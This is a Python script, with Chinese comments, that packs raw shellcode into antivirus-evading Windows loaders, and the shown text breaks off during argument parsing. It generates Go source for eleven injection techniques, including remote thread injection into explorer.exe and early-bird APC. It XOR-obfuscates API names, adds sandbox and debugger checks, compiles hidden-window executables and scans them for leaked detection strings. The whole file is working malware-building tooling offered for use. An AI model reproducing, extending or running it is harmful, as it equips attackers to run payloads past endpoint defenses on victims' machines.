#!/usr/bin/env python3
"""Packer - Shellcode 免杀加载器一键打包
用法: python build.py <shellcode.bin> [--output-dir result/] [--technique createthread|all] [-n 5]
  不指定技术 → 随机选 1 个
  --technique X → 指定技术
  --technique all → 全部技术各生成一个
  -n N → 随机选 N 个技术
"""
import os, sys, random, string, struct, subprocess, glob as globmod, io

sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding='utf-8', errors='replace')
sys.stderr = io.TextIOWrapper(sys.stderr.buffer, encoding='utf-8', errors='replace')

# ══════════════════════════════════════════
# 工具函数
# ══════════════════════════════════════════
SKILL_DIR = os.path.dirname(os.path.abspath(__file__))
TOOLS_DIR = os.path.join(os.path.dirname(SKILL_DIR), 'tools')
SGN_PATH = os.path.join(TOOLS_DIR, 'sgn.exe')

VALID_TECHNIQUES = ['createthread', 'threadpoolwait', 'timerqueue', 'syscallcall', 'funcpointer',
                    'fiber', 'remotethread', 'earlybird', 'mapping', 'apcself', 'callback']
GO_RUNTIME_OK = {'kernel32.dll', 'ntdll.dll', 'VirtualAlloc', 'CreateThread', 'WaitForSingleObject', 'CreateEventW', 'SetEvent', 'GetCurrentThread'}

def step(n, total, msg):
    print(f'\n{"="*50}')
    print(f'  [{n}/{total}] {msg}')
    print(f'{"="*50}')

def rn(n=4):
    return ''.join(random.choice(string.ascii_lowercase) for _ in range(n))

def rk():
    return random.randint(0x41, 0xBE)

def xenc(s, key):
    b = [c ^ key for c in s.encode()]
    assert ''.join(chr(c ^ key) for c in b) == s, f'XOR roundtrip failed: {s}'
    return b

def to_go_bytes(arr):
    return ','.join(f'0x{x:02X}' for x in arr)

# ══════════════════════════════════════════
# 单技术：生成 + 编译 + 验证
# ══════════════════════════════════════════
def build_one(tech, shellcode, sc_bytes, output_dir, base_name, idx, total, antisanbox=False, antidebug=False):
    """为一种注入技术生成 Go 源码、编译、验证。返回 (exe_path, exe_size, tech_desc) 或 None。"""
    label = f'[{idx}/{total}]' if total > 1 else ''

    # ── 全随机化变量 ──
    fn_xor = rn(3)
    fn_net = rn(3)
    j1, j2 = rn(3), rn(3)
    v1, v2 = rn(3), rn(3)

    net_targets = ['www.baidu.com:80', 'www.qq.com:80', 'www.taobao.com:80', 'www.163.com:80', 'www.jd.com:80']
    net_target = random.choice(net_targets)
    junk_size = random.randint(32, 128)
    junk_expr = f'{random.randint(100, 9999)} * {random.randint(2, 99)}'

    # ── 反沙箱/反调试 guard（--antisanbox / --antidebug，2026-12-21 新增）──
    if antisanbox or antidebug:
        fn_sb = 'f' + rn(3)
        g = []
        g.append('func %s() {' % fn_sb)
        if antisanbox:
            # 1) 语言：系统 UI 语言必须为中文（LANGID 低 10 位 = 0x04）
            g.append('\tk32 := syscall.NewLazyDLL("kernel32.dll")')
            g.append('\tpLang := k32.NewProc("GetUserDefaultUILanguage")')
            g.append('\trl, _, _ := pLang.Call()')
            g.append('\tif uint32(rl)&0x3ff != 0x04 { os.Exit(0) }')
            # 2) 开机时间 > 10 分钟（GetTickCount）
            g.append('\tpTick := k32.NewProc("GetTickCount")')
            g.append('\tt, _, _ := pTick.Call()')
            g.append('\tif t < 600000 { os.Exit(0) }')
        else:
            g.append('\tk32 := syscall.NewLazyDLL("kernel32.dll")')
        # 3) 调试器检测（IsDebuggerPresent）
        g.append('\tpDbg := k32.NewProc("IsDebuggerPresent")')
        g.append('\td, _, _ := pDbg.Call()')
        g.append('\tif d != 0 { os.Exit(0) }')
        g.append('}')
        guard_func = '\n'.join(g)
        guard_call = '\t%s()' % fn_sb
    else:
        guard_func = ''
        guard_call = ''

    go_header = f'''package main

import (
\t"net"
\t"os"
\t"syscall"
\t"time"
\t"unsafe"
)

func {fn_xor}(d []byte, k byte) string {{
\tb := make([]byte, len(d))
\tfor i := range d {{
\t\tb[i] = d[i] ^ k
\t}}
\treturn string(b)
}}

func {fn_net}() {{
\tc, e := net.DialTimeout("tcp", "{net_target}", 5*time.Second)
\tif e != nil {{
\t\tos.Exit(0)
\t}}
\tc.Close()
}}
{guard_func}
func main() {{
\t{fn_net}()
{guard_call}

\t_{j1} := make([]byte, {junk_size})
\t_ = _{j1}

'''

    # ── 技术特定代码 ──
    if tech == 'createthread':
        k1, k2, k3, k4, k5 = rk(), rk(), rk(), rk(), rk()
        go_body = f'''\td1 := []byte{{{to_go_bytes(xenc('kernel32.dll', k1))}}}
\td2 := []byte{{{to_go_bytes(xenc('ntdll.dll', k2))}}}
\td3 := []byte{{{to_go_bytes(xenc('VirtualAlloc', k3))}}}
\td4 := []byte{{{to_go_bytes(xenc('RtlMoveMemory', k4))}}}
\td5 := []byte{{{to_go_bytes(xenc('CreateThread', k3))}}}
\td6 := []byte{{{to_go_bytes(xenc('WaitForSingleObject', k5))}}}

\t{v1}, _ := syscall.LoadLibrary({fn_xor}(d1, 0x{k1:02X}))
\t{v2}, _ := syscall.LoadLibrary({fn_xor}(d2, 0x{k2:02X}))

\tpVA, _ := syscall.GetProcAddress({v1}, {fn_xor}(d3, 0x{k3:02X}))
\tpRM, _ := syscall.GetProcAddress({v2}, {fn_xor}(d4, 0x{k4:02X}))
\tpCT, _ := syscall.GetProcAddress({v1}, {fn_xor}(d5, 0x{k3:02X}))
\tpWS, _ := syscall.GetProcAddress({v1}, {fn_xor}(d6, 0x{k5:02X}))

\tsc := []byte{{{sc_bytes}}}

\t_{j2} := {junk_expr}
\t_ = _{j2}

\taddr, _, _ := syscall.SyscallN(pVA, 0, uintptr(len(sc)), 0x1000|0x2000, 0x40)
\tsyscall.SyscallN(pRM, addr, uintptr(unsafe.Pointer(&sc[0])), uintptr(len(sc)))
\tvar tid uint32
\th, _, _ := syscall.SyscallN(pCT, 0, 0, addr, 0, 0, uintptr(unsafe.Pointer(&tid)))
\tsyscall.SyscallN(pWS, h, 0xFFFFFFFF)
}}
'''
        hidden = ['kernel32.dll', 'ntdll.dll', 'VirtualAlloc', 'RtlMoveMemory', 'CreateThread', 'WaitForSingleObject']
        tech_desc = 'VirtualAlloc + CreateThread'

    elif tech == 'threadpoolwait':
        k1, k2, k3, k4, k5 = rk(), rk(), rk(), rk(), rk()
        go_body = f'''\td1 := []byte{{{to_go_bytes(xenc('kernel32.dll', k1))}}}
\td2 := []byte{{{to_go_bytes(xenc('ntdll.dll', k2))}}}
\td3 := []byte{{{to_go_bytes(xenc('VirtualAlloc', k3))}}}
\td4 := []byte{{{to_go_bytes(xenc('RtlMoveMemory', k4))}}}
\td5 := []byte{{{to_go_bytes(xenc('CreateEventW', k5))}}}
\td6 := []byte{{{to_go_bytes(xenc('CreateThreadpoolWait', k5))}}}
\td7 := []byte{{{to_go_bytes(xenc('SetThreadpoolWait', k5))}}}
\td8 := []byte{{{to_go_bytes(xenc('SetEvent', k5))}}}
\td9 := []byte{{{to_go_bytes(xenc('WaitForThreadpoolWaitCallbacks', k5))}}}

\t{v1}, _ := syscall.LoadLibrary({fn_xor}(d1, 0x{k1:02X}))
\t{v2}, _ := syscall.LoadLibrary({fn_xor}(d2, 0x{k2:02X}))

\tpVA, _ := syscall.GetProcAddress({v1}, {fn_xor}(d3, 0x{k3:02X}))
\tpRM, _ := syscall.GetProcAddress({v2}, {fn_xor}(d4, 0x{k4:02X}))
\tpCE, _ := syscall.GetProcAddress({v1}, {fn_xor}(d5, 0x{k5:02X}))
\tpCTPW, _ := syscall.GetProcAddress({v1}, {fn_xor}(d6, 0x{k5:02X}))
\tpSTPW, _ := syscall.GetProcAddress({v1}, {fn_xor}(d7, 0x{k5:02X}))
\tpSE, _ := syscall.GetProcAddress({v1}, {fn_xor}(d8, 0x{k5:02X}))
\tpWTPWC, _ := syscall.GetProcAddress({v1}, {fn_xor}(d9, 0x{k5:02X}))

\tsc := []byte{{{sc_bytes}}}

\t_{j2} := {junk_expr}
\t_ = _{j2}

\thEvent, _, _ := syscall.SyscallN(pCE, 0, 0, 0, 0)
\taddr, _, _ := syscall.SyscallN(pVA, 0, uintptr(len(sc)), 0x1000|0x2000, 0x40)
\tsyscall.SyscallN(pRM, addr, uintptr(unsafe.Pointer(&sc[0])), uintptr(len(sc)))
\tptp, _, _ := syscall.SyscallN(pCTPW, addr, 0, 0)
\tsyscall.SyscallN(pSTPW, ptp, hEvent, 0)
\tsyscall.SyscallN(pSE, hEvent)
\tsyscall.SyscallN(pWTPWC, ptp, 0)
\tselect {{}}
}}
'''
        hidden = ['kernel32.dll', 'ntdll.dll', 'VirtualAlloc', 'RtlMoveMemory', 'CreateEventW',
                  'CreateThreadpoolWait', 'SetThreadpoolWait', 'SetEvent', 'WaitForThreadpoolWaitCallbacks']
        tech_desc = 'VirtualAlloc + ThreadPoolWait'

    elif tech == 'timerqueue':
        k1, k2, k3, k4, k5 = rk(), rk(), rk(), rk(), rk()
        go_body = f'''\td1 := []byte{{{to_go_bytes(xenc('kernel32.dll', k1))}}}
\td2 := []byte{{{to_go_bytes(xenc('ntdll.dll', k2))}}}
\td3 := []byte{{{to_go_bytes(xenc('VirtualAlloc', k3))}}}
\td4 := []byte{{{to_go_bytes(xenc('RtlMoveMemory', k4))}}}
\td5 := []byte{{{to_go_bytes(xenc('CreateTimerQueue', k5))}}}
\td6 := []byte{{{to_go_bytes(xenc('CreateEventW', k5))}}}
\td7 := []byte{{{to_go_bytes(xenc('CreateTimerQueueTimer', k5))}}}
\td8 := []byte{{{to_go_bytes(xenc('WaitForSingleObject', k5))}}}

\t{v1}, _ := syscall.LoadLibrary({fn_xor}(d1, 0x{k1:02X}))
\t{v2}, _ := syscall.LoadLibrary({fn_xor}(d2, 0x{k2:02X}))

\tpVA, _ := syscall.GetProcAddress({v1}, {fn_xor}(d3, 0x{k3:02X}))
\tpRM, _ := syscall.GetProcAddress({v2}, {fn_xor}(d4, 0x{k4:02X}))
\tpCTQ, _ := syscall.GetProcAddress({v1}, {fn_xor}(d5, 0x{k5:02X}))
\tpCE, _ := syscall.GetProcAddress({v1}, {fn_xor}(d6, 0x{k5:02X}))
\tpCTQT, _ := syscall.GetProcAddress({v1}, {fn_xor}(d7, 0x{k5:02X}))
\tpWSO, _ := syscall.GetProcAddress({v1}, {fn_xor}(d8, 0x{k5:02X}))

\tsc := []byte{{{sc_bytes}}}

\t_{j2} := {junk_expr}
\t_ = _{j2}

\taddr, _, _ := syscall.SyscallN(pVA, 0, uintptr(len(sc)), 0x1000|0x2000, 0x40)
\tsyscall.SyscallN(pRM, addr, uintptr(unsafe.Pointer(&sc[0])), uintptr(len(sc)))
\tqueue, _, _ := syscall.SyscallN(pCTQ)
\tgDoneEvent, _, _ := syscall.SyscallN(pCE, 0, 1, 0, 0)
\tvar timer uintptr
\tsyscall.SyscallN(pCTQT, uintptr(unsafe.Pointer(&timer)), queue, addr, 0, 100, 0, 0)
\tsyscall.SyscallN(pWSO, gDoneEvent, 0xFFFFFFFF)
}}
'''
        hidden = ['kernel32.dll', 'ntdll.dll', 'VirtualAlloc', 'RtlMoveMemory',
                  'CreateTimerQueue', 'CreateEventW', 'CreateTimerQueueTimer', 'WaitForSingleObject']
        tech_desc = 'VirtualAlloc + TimerQueue'

    elif tech == 'syscallcall':
        k1, k2, k3, k4 = rk(), rk(), rk(), rk()
        go_body = f'''\td1 := []byte{{{to_go_bytes(xenc('kernel32.dll', k1))}}}
\td2 := []byte{{{to_go_bytes(xenc('ntdll.dll', k2))}}}
\td3 := []byte{{{to_go_bytes(xenc('VirtualAlloc', k3))}}}
\td4 := []byte{{{to_go_bytes(xenc('RtlMoveMemory', k4))}}}

\t{v1}, _ := syscall.LoadLibrary({fn_xor}(d1, 0x{k1:02X}))
\t{v2}, _ := syscall.LoadLibrary({fn_xor}(d2, 0x{k2:02X}))

\tpVA, _ := syscall.GetProcAddress({v1}, {fn_xor}(d3, 0x{k3:02X}))
\tpRM, _ := syscall.GetProcAddress({v2}, {fn_xor}(d4, 0x{k4:02X}))

\tsc := []byte{{{sc_bytes}}}

\t_{j2} := {junk_expr}
\t_ = _{j2}

\taddr, _, _ := syscall.SyscallN(pVA, 0, uintptr(len(sc)), 0x1000|0x2000, 0x40)
\tsyscall.SyscallN(pRM, addr, uintptr(unsafe.Pointer(&sc[0])), uintptr(len(sc)))
\tsyscall.SyscallN(addr)
}}
'''
        hidden = ['kernel32.dll', 'ntdll.dll', 'VirtualAlloc', 'RtlMoveMemory']
        tech_desc = '直接地址调用 (SyscallN)'

    elif tech == 'funcpointer':
        k1, k2, k3, k4 = rk(), rk(), rk(), rk()
        fp = rn(3)
        go_body = f'''\td1 := []byte{{{to_go_bytes(xenc('kernel32.dll', k1))}}}
\td2 := []byte{{{to_go_bytes(xenc('ntdll.dll', k2))}}}
\td3 := []byte{{{to_go_bytes(xenc('VirtualAlloc', k3))}}}
\td4 := []byte{{{to_go_bytes(xenc('RtlMoveMemory', k4))}}}

\t{v1}, _ := syscall.LoadLibrary({fn_xor}(d1, 0x{k1:02X}))
\t{v2}, _ := syscall.LoadLibrary({fn_xor}(d2, 0x{k2:02X}))

\tpVA, _ := syscall.GetProcAddress({v1}, {fn_xor}(d3, 0x{k3:02X}))
\tpRM, _ := syscall.GetProcAddress({v2}, {fn_xor}(d4, 0x{k4:02X}))

\tsc := []byte{{{sc_bytes}}}

\t_{j2} := {junk_expr}
\t_ = _{j2}

\taddr, _, _ := syscall.SyscallN(pVA, 0, uintptr(len(sc)), 0x1000|0x2000, 0x40)
\tsyscall.SyscallN(pRM, addr, uintptr(unsafe.Pointer(&sc[0])), uintptr(len(sc)))
\t{fp} := func() {{}}
\t*(**uintptr)(unsafe.Pointer(&{fp})) = &addr
\t{fp}()
\tselect {{}}
}}
'''
        hidden = ['kernel32.dll', 'ntdll.dll', 'VirtualAlloc', 'RtlMoveMemory']
        tech_desc = '函数指针覆盖 (Function Pointer)'

    elif tech == 'fiber':
        k1, k2, k3, k4, k5 = rk(), rk(), rk(), rk(), rk()
        go_body = f'''\td1 := []byte{{{to_go_bytes(xenc('kernel32.dll', k1))}}}
\td2 := []byte{{{to_go_bytes(xenc('ntdll.dll', k2))}}}
\td3 := []byte{{{to_go_bytes(xenc('VirtualAlloc', k3))}}}
\td4 := []byte{{{to_go_bytes(xenc('RtlMoveMemory', k4))}}}
\td5 := []byte{{{to_go_bytes(xenc('ConvertThreadToFiber', k3))}}}
\td6 := []byte{{{to_go_bytes(xenc('CreateFiber', k3))}}}
\td7 := []byte{{{to_go_bytes(xenc('SwitchToFiber', k5))}}}

\t{v1}, _ := syscall.LoadLibrary({fn_xor}(d1, 0x{k1:02X}))
\t{v2}, _ := syscall.LoadLibrary({fn_xor}(d2, 0x{k2:02X}))

\tpVA, _ := syscall.GetProcAddress({v1}, {fn_xor}(d3, 0x{k3:02X}))
\tpRM, _ := syscall.GetProcAddress({v2}, {fn_xor}(d4, 0x{k4:02X}))
\tpCTTF, _ := syscall.GetProcAddress({v1}, {fn_xor}(d5, 0x{k3:02X}))
\tpCF, _ := syscall.GetProcAddress({v1}, {fn_xor}(d6, 0x{k3:02X}))
\tpSTF, _ := syscall.GetProcAddress({v1}, {fn_xor}(d7, 0x{k5:02X}))

\tsc := []byte{{{sc_bytes}}}

\t_{j2} := {junk_expr}
\t_ = _{j2}

\tsyscall.SyscallN(pCTTF, 0)
\taddr, _, _ := syscall.SyscallN(pVA, 0, uintptr(len(sc)), 0x1000|0x2000, 0x40)
\tsyscall.SyscallN(pRM, addr, uintptr(unsafe.Pointer(&sc[0])), uintptr(len(sc)))
\tfiber, _, _ := syscall.SyscallN(pCF, 0, addr, 0)
\tsyscall.SyscallN(pSTF, fiber)
}}
'''
        hidden = ['kernel32.dll', 'ntdll.dll', 'VirtualAlloc', 'RtlMoveMemory', 'ConvertThreadToFiber', 'CreateFiber', 'SwitchToFiber']
        tech_desc = 'Fiber 执行 (ConvertThreadToFiber + SwitchToFiber)'

    elif tech == 'mapping':
        k1, k2, k3, k4, k5 = rk(), rk(), rk(), rk(), rk()
        go_body = f'''\td1 := []byte{{{to_go_bytes(xenc('kernel32.dll', k1))}}}
\td2 := []byte{{{to_go_bytes(xenc('ntdll.dll', k2))}}}
\td3 := []byte{{{to_go_bytes(xenc('CreateFileMappingW', k3))}}}
\td4 := []byte{{{to_go_bytes(xenc('MapViewOfFile', k4))}}}
\td5 := []byte{{{to_go_bytes(xenc('RtlMoveMemory', k3))}}}
\td6 := []byte{{{to_go_bytes(xenc('CreateThread', k5))}}}
\td7 := []byte{{{to_go_bytes(xenc('WaitForSingleObject', k5))}}}

\t{v1}, _ := syscall.LoadLibrary({fn_xor}(d1, 0x{k1:02X}))
\t{v2}, _ := syscall.LoadLibrary({fn_xor}(d2, 0x{k2:02X}))

\tpCFM, _ := syscall.GetProcAddress({v1}, {fn_xor}(d3, 0x{k3:02X}))
\tpMVF, _ := syscall.GetProcAddress({v1}, {fn_xor}(d4, 0x{k4:02X}))
\tpRM, _ := syscall.GetProcAddress({v2}, {fn_xor}(d5, 0x{k3:02X}))
\tpCT, _ := syscall.GetProcAddress({v1}, {fn_xor}(d6, 0x{k5:02X}))
\tpWSO, _ := syscall.GetProcAddress({v1}, {fn_xor}(d7, 0x{k5:02X}))

\tsc := []byte{{{sc_bytes}}}

\t_{j2} := {junk_expr}
\t_ = _{j2}

\thMap, _, _ := syscall.SyscallN(pCFM, ^uintptr(0), 0, 0x40, 0, uintptr(len(sc)), 0)
\taddr, _, _ := syscall.SyscallN(pMVF, hMap, 0x2, 0, 0, uintptr(len(sc)))
\tsyscall.SyscallN(pRM, addr, uintptr(unsafe.Pointer(&sc[0])), uintptr(len(sc)))
\tvar tid uint32
\th, _, _ := syscall.SyscallN(pCT, 0, 0, addr, 0, 0, uintptr(unsafe.Pointer(&tid)))
\tsyscall.SyscallN(pWSO, h, 0xFFFFFFFF)
}}
'''
        hidden = ['kernel32.dll', 'ntdll.dll', 'CreateFileMappingW', 'MapViewOfFile', 'RtlMoveMemory', 'CreateThread', 'WaitForSingleObject']
        tech_desc = '映射注入 (CreateFileMappingW + MapViewOfFile)'

    elif tech == 'apcself':
        k1, k2, k3, k4, k5 = rk(), rk(), rk(), rk(), rk()
        go_body = f'''\td1 := []byte{{{to_go_bytes(xenc('kernel32.dll', k1))}}}
\td2 := []byte{{{to_go_bytes(xenc('ntdll.dll', k2))}}}
\td3 := []byte{{{to_go_bytes(xenc('VirtualAlloc', k3))}}}
\td4 := []byte{{{to_go_bytes(xenc('RtlMoveMemory', k4))}}}
\td5 := []byte{{{to_go_bytes(xenc('GetCurrentThread', k3))}}}
\td6 := []byte{{{to_go_bytes(xenc('QueueUserAPC', k5))}}}
\td7 := []byte{{{to_go_bytes(xenc('SleepEx', k5))}}}

\t{v1}, _ := syscall.LoadLibrary({fn_xor}(d1, 0x{k1:02X}))
\t{v2}, _ := syscall.LoadLibrary({fn_xor}(d2, 0x{k2:02X}))

\tpVA, _ := syscall.GetProcAddress({v1}, {fn_xor}(d3, 0x{k3:02X}))
\tpRM, _ := syscall.GetProcAddress({v2}, {fn_xor}(d4, 0x{k4:02X}))
\tpGCT, _ := syscall.GetProcAddress({v1}, {fn_xor}(d5, 0x{k3:02X}))
\tpQUA, _ := syscall.GetProcAddress({v1}, {fn_xor}(d6, 0x{k5:02X}))
\tpSE, _ := syscall.GetProcAddress({v1}, {fn_xor}(d7, 0x{k5:02X}))

\tsc := []byte{{{sc_bytes}}}

\t_{j2} := {junk_expr}
\t_ = _{j2}

\taddr, _, _ := syscall.SyscallN(pVA, 0, uintptr(len(sc)), 0x1000|0x2000, 0x40)
\tsyscall.SyscallN(pRM, addr, uintptr(unsafe.Pointer(&sc[0])), uintptr(len(sc)))
\th, _, _ := syscall.SyscallN(pGCT)
\tsyscall.SyscallN(pQUA, addr, h, 0)
\tsyscall.SyscallN(pSE, 0, 1)
}}
'''
        hidden = ['kernel32.dll', 'ntdll.dll', 'VirtualAlloc', 'RtlMoveMemory', 'GetCurrentThread', 'QueueUserAPC', 'SleepEx']
        tech_desc = 'APC 自注入 (QueueUserAPC + SleepEx)'

    elif tech == 'callback':
        k1, k2, k3, k4 = rk(), rk(), rk(), rk()
        go_body = f'''\td1 := []byte{{{to_go_bytes(xenc('kernel32.dll', k1))}}}
\td2 := []byte{{{to_go_bytes(xenc('ntdll.dll', k2))}}}
\td3 := []byte{{{to_go_bytes(xenc('VirtualAlloc', k3))}}}
\td4 := []byte{{{to_go_bytes(xenc('RtlMoveMemory', k4))}}}
\td5 := []byte{{{to_go_bytes(xenc('EnumSystemLocalesA', k3))}}}

\t{v1}, _ := syscall.LoadLibrary({fn_xor}(d1, 0x{k1:02X}))
\t{v2}, _ := syscall.LoadLibrary({fn_xor}(d2, 0x{k2:02X}))

\tpVA, _ := syscall.GetProcAddress({v1}, {fn_xor}(d3, 0x{k3:02X}))
\tpRM, _ := syscall.GetProcAddress({v2}, {fn_xor}(d4, 0x{k4:02X}))
\tpESL, _ := syscall.GetProcAddress({v1}, {fn_xor}(d5, 0x{k3:02X}))

\tsc := []byte{{{sc_bytes}}}

\t_{j2} := {junk_expr}
\t_ = _{j2}

\taddr, _, _ := syscall.SyscallN(pVA, 0, uintptr(len(sc)), 0x1000|0x2000, 0x40)
\tsyscall.SyscallN(pRM, addr, uintptr(unsafe.Pointer(&sc[0])), uintptr(len(sc)))
\tsyscall.SyscallN(pESL, addr, 0)
}}
'''
        hidden = ['kernel32.dll', 'ntdll.dll', 'VirtualAlloc', 'RtlMoveMemory', 'EnumSystemLocalesA']
        tech_desc = '回调执行 (EnumSystemLocalesA)'

    elif tech == 'remotethread':
        k1, k2, k3, k4, k5 = rk(), rk(), rk(), rk(), rk()
        go_body = f'''\td1 := []byte{{{to_go_bytes(xenc('kernel32.dll', k1))}}}
\td3 := []byte{{{to_go_bytes(xenc('OpenProcess', k3))}}}
\td4 := []byte{{{to_go_bytes(xenc('VirtualAllocEx', k4))}}}
\td5 := []byte{{{to_go_bytes(xenc('WriteProcessMemory', k3))}}}
\td6 := []byte{{{to_go_bytes(xenc('CreateRemoteThread', k5))}}}
\td7 := []byte{{{to_go_bytes(xenc('CreateToolhelp32Snapshot', k5))}}}
\td8 := []byte{{{to_go_bytes(xenc('Process32FirstW', k5))}}}
\td9 := []byte{{{to_go_bytes(xenc('Process32NextW', k5))}}}

\ttype ProcEntry struct {{
\t\tSize uint32; Usage uint32; Pid uint32; HeapID uintptr; ModID uint32; Thr uint32
\t\tPPid uint32; Pri int32; Flags uint32; Exe [260]uint16
\t}}

\t{v1}, _ := syscall.LoadLibrary({fn_xor}(d1, 0x{k1:02X}))

\tpOP, _ := syscall.GetProcAddress({v1}, {fn_xor}(d3, 0x{k3:02X}))
\tpVAEx, _ := syscall.GetProcAddress({v1}, {fn_xor}(d4, 0x{k4:02X}))
\tpWPM, _ := syscall.GetProcAddress({v1}, {fn_xor}(d5, 0x{k3:02X}))
\tpCRT, _ := syscall.GetProcAddress({v1}, {fn_xor}(d6, 0x{k5:02X}))
\tpSnap, _ := syscall.GetProcAddress({v1}, {fn_xor}(d7, 0x{k5:02X}))
\tpP32F, _ := syscall.GetProcAddress({v1}, {fn_xor}(d8, 0x{k5:02X}))
\tpP32N, _ := syscall.GetProcAddress({v1}, {fn_xor}(d9, 0x{k5:02X}))

\tsc := []byte{{{sc_bytes}}}

\t_{j2} := {junk_expr}
\t_ = _{j2}

\ths, _, _ := syscall.SyscallN(pSnap, 0x2, 0)
\tvar pe ProcEntry
\tpe.Size = uint32(unsafe.Sizeof(pe))
\tvar pid uint32
\tr, _, _ := syscall.SyscallN(pP32F, hs, uintptr(unsafe.Pointer(&pe)))
\tfor r != 0 {{
\t\tif syscall.UTF16ToString(pe.Exe[:]) == "explorer.exe" {{
\t\t\tpid = pe.Pid
\t\t\tbreak
\t\t}}
\t\tr, _, _ = syscall.SyscallN(pP32N, hs, uintptr(unsafe.Pointer(&pe)))
\t}}
\thp, _, _ := syscall.SyscallN(pOP, 0x1F0FFF, 0, uintptr(pid))
\taddr, _, _ := syscall.SyscallN(pVAEx, hp, 0, uintptr(len(sc)), 0x1000|0x2000, 0x40)
\tsyscall.SyscallN(pWPM, hp, addr, uintptr(unsafe.Pointer(&sc[0])), uintptr(len(sc)), 0)
\tvar tid uint32
\tsyscall.SyscallN(pCRT, hp, 0, 0, addr, 0, 0, uintptr(unsafe.Pointer(&tid)))
}}
'''
        hidden = ['kernel32.dll', 'ntdll.dll', 'OpenProcess', 'VirtualAllocEx', 'WriteProcessMemory', 'CreateRemoteThread', 'CreateToolhelp32Snapshot', 'Process32FirstW', 'Process32NextW']
        tech_desc = '远程线程注入 (注入 explorer.exe)'

    elif tech == 'earlybird':
        k1, k2, k3, k4 = rk(), rk(), rk(), rk()
        go_body = f'''\td1 := []byte{{{to_go_bytes(xenc('kernel32.dll', k1))}}}
\td3 := []byte{{{to_go_bytes(xenc('CreateProcessW', k3))}}}
\td4 := []byte{{{to_go_bytes(xenc('VirtualAllocEx', k4))}}}
\td5 := []byte{{{to_go_bytes(xenc('WriteProcessMemory', k3))}}}
\td6 := []byte{{{to_go_bytes(xenc('QueueUserAPC', k4))}}}
\td7 := []byte{{{to_go_bytes(xenc('ResumeThread', k3))}}}
\td8 := []byte{{{to_go_bytes(xenc('C:\\\\Windows\\\\System32\\\\RuntimeBroker.exe', k4))}}}

\ttype Si struct {{
\t\tCB uint32; Res1 *uint16; Desk *uint16; Title *uint16; X uint32; Y uint32
\t\tXS uint32; YS uint32; XC uint32; YC uint32; Fill uint32; Flags uint32
\t\tShow uint16; Res2 uint16; Res3 *byte; In uintptr; Out uintptr; Err uintptr
\t}}
\ttype Pi struct {{
\t\tProc uintptr; Thr uintptr; Pid uint32; Tid uint32
\t}}

\t{v1}, _ := syscall.LoadLibrary({fn_xor}(d1, 0x{k1:02X}))

\tpCPW, _ := syscall.GetProcAddress({v1}, {fn_xor}(d3, 0x{k3:02X}))
\tpVAEx, _ := syscall.GetProcAddress({v1}, {fn_xor}(d4, 0x{k4:02X}))
\tpWPM, _ := syscall.GetProcAddress({v1}, {fn_xor}(d5, 0x{k3:02X}))
\tpQUA, _ := syscall.GetProcAddress({v1}, {fn_xor}(d6, 0x{k4:02X}))
\tpRT, _ := syscall.GetProcAddress({v1}, {fn_xor}(d7, 0x{k3:02X}))

\tsc := []byte{{{sc_bytes}}}

\t_{j2} := {junk_expr}
\t_ = _{j2}

\tvar si Si
\tsi.CB = uint32(unsafe.Sizeof(si))
\tvar pi Pi
\tcmd := syscall.StringToUTF16Ptr({fn_xor}(d8, 0x{k4:02X}))
\tr, _, _ := syscall.SyscallN(pCPW, 0, uintptr(unsafe.Pointer(cmd)), 0, 0, 0, 0x4, 0, 0, uintptr(unsafe.Pointer(&si)), uintptr(unsafe.Pointer(&pi)))
\tif r == 0 {{
\t\treturn
\t}}
\taddr, _, _ := syscall.SyscallN(pVAEx, pi.Proc, 0, uintptr(len(sc)), 0x1000|0x2000, 0x40)
\tsyscall.SyscallN(pWPM, pi.Proc, addr, uintptr(unsafe.Pointer(&sc[0])), uintptr(len(sc)), 0)
\tsyscall.SyscallN(pQUA, addr, pi.Thr, 0)
\tsyscall.SyscallN(pRT, pi.Thr)
}}
'''
        hidden = ['kernel32.dll', 'ntdll.dll', 'CreateProcessW', 'VirtualAllocEx', 'WriteProcessMemory', 'QueueUserAPC', 'ResumeThread']
        tech_desc = 'Early Bird APC (挂起进程 + QueueUserAPC)'

    go_src = go_header + go_body

    # ── 写源码 ──
    if total > 1:
        go_name = os.path.join(output_dir, f'loader_{tech}.go')
        exe_name = f'{base_name}_{tech}.exe'
    else:
        go_name = os.path.join(output_dir, 'loader.go')
        exe_name = f'{base_name}.exe'

    with open(go_name, 'w', encoding='utf-8') as f:
        f.write(go_src)

    print(f'\n  {label} 技术: {tech} ({tech_desc})')
    print(f'  源码: {go_name}')
    print(f'  联网检测: {net_target}')

    # ── 编译 ──
    exe_path = os.path.join(output_dir, exe_name)
    env = os.environ.copy()
    env['GOOS'] = 'windows'
    env['GOARCH'] = 'amd64'

    cmd = ['go', 'build', '-trimpath', '-ldflags=-s -w -H windowsgui', '-o', exe_path, go_name]
    r = subprocess.run(cmd, capture_output=True, env=env)
    if r.returncode != 0:
        print(f'  [!] 编译失败! ({tech})')
        print(r.stderr.decode('utf-8', errors='replace'))
        return None

    exe_size = os.path.getsize(exe_path)
    print(f'  产物: {exe_name} ({exe_size:,} bytes, {exe_size/1024:.1f} KB)')

    # ── 验证 ──
    with open(exe_path, 'rb') as f:
        hdr = f.read(2)
    if hdr != b'MZ':
        print(f'  [!] 无效 PE 文件! ({tech})')
        return None

    with open(exe_path, 'rb') as f:
        content = f.read()

    leaked = []
    sensitive = [api for api in hidden if api not in GO_RUNTIME_OK]
    sensitive.extend(['AmsiScanBuffer', 'EtwEventWrite'])
    for s in sensitive:
        if s.encode() in content:
            leaked.append(s)

    if leaked:
        print(f'  [!] 字符串泄露: {", ".join(leaked)}')
    else:
        print(f'  验证: OK')

    return (exe_path, exe_size, tech_desc)


# ══════════════════════════════════════════
# 参数解析
# ══════════════════════════════════════════
if len(sys.argv) < 2:
    print(f'用法: {sys.argv[0]} <shellcode.bin> [选项]')
    print(f'  --output-dir DIR      输出目录 (默认 result/)')
    print(f'  --technique TECH      指定技术 / all 全部生成')
    print(f'  -n N                  随机选 N 个技术')
    print(f'  --antisanbox          加反沙箱检测（语言/开机时间/调试器）')
    print(f'  --antidebug           只加调试器检测（轻量）')
    print(f'  不指定                随机选 1 个技术')
    print(f'\n可用技术: {", ".join(VALID_TECHNIQUES)}')
    sys.exit(1)

shellcode_path = sys.argv[1]
output_dir = 'result'
technique_arg = None
n_count = None
antisanbox = False
antidebug = False

i = 2
while i < len(sys.argv):
    if sys.argv[i] == '--output-dir' and i + 1 < len(sys.argv):
        output_dir = sys.argv[i + 1]
        i += 2
